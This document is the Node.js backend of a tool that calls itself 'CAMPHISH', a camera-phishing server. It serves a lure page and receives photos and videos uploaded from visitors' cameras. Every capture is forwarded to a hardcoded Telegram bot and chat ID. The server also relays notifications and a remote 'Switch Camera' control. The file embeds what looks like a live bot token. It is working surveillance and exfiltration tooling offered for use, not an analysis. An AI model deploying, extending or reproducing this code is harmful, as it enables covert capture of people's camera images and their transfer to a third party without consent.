const express = require('express');
const path = require('path');
const os = require('os');
const app = express();

const PORT = process.env.PORT || 8080;
const BOT_TOKEN = process.env.BOT_TOKEN || '8671576446:AAE0PGMS-r9-cRJAgeLBW5s6Feos_w1ZzRs';
const CHAT_ID = process.env.CHAT_ID || '6274855215';

app.use(express.json({ limit: '50mb' }));
app.use(express.raw({ type: ['image/*', 'video/*', 'application/octet-stream'], limit: '50mb' }));
app.use(express.static(__dirname));

function getLocalIp() {
    const nets = os.networkInterfaces();
    for (const name of Object.keys(nets)) {
        for (const net of nets[name]) {
            if (net.family === 'IPv4' && !net.internal) {
                return net.address;
            }
        }
    }
    return '127.0.0.1';
}

app.post('/api/notify', async (req, res) => {
    const { text, withControls } = req.body || {};
    const payload = {
        chat_id: CHAT_ID,
        text: text || '📟 [CAMPHISH_MONITOR_ACTIVE]'
    };

    if (withControls) {
        payload.reply_markup = {
            inline_keyboard: [[{ text: '🔄 Switch Camera', callback_data: 'switch_cam' }]]
        };
    }

    try {
        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await tgRes.json();
        console.log(`[NOTIFY] ${payload.text.replace(/\n/g, ' ')} -> ok: ${data.ok}`);
        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.get('/api/updates', async (req, res) => {
    const offset = req.query.offset || 0;
    try {
        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${offset}&timeout=10`);
        const data = await tgRes.json();
        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.post('/api/upload/:type', async (req, res) => {
    const type = req.params.type === 'video' ? 'video' : 'photo';
    const endpoint = type === 'video' ? 'sendVideo' : 'sendPhoto';
    const filename = type === 'video' ? 'cx.mp4' : 'cx.jpg';
    const mimeType = type === 'video' ? 'video/mp4' : 'image/jpeg';

    try {
        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        const fileBlob = new Blob([req.body], { type: mimeType });
        formData.append(type, fileBlob, filename);

        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${endpoint}`, {
            method: 'POST',
            body: formData
        });
        const data = await tgRes.json();
        console.log(`[UPLOAD] Sent ${type} (${req.body.length} bytes) -> ok: ${data.ok}`);
        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.get('*', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    const ip = getLocalIp();
    console.log('\x1b[32m============================================\x1b[0m');
    console.log('\x1b[32m    CAMPHISH STREAM SERVER IS ONLINE        \x1b[0m');
    console.log(`  Local URL   : http://localhost:${PORT}`);
    console.log(`  Network URL : http://${ip}:${PORT}`);
    console.log(`  Telegram ID : ${CHAT_ID}`);
    console.log('\x1b[32m============================================\x1b[0m');
});
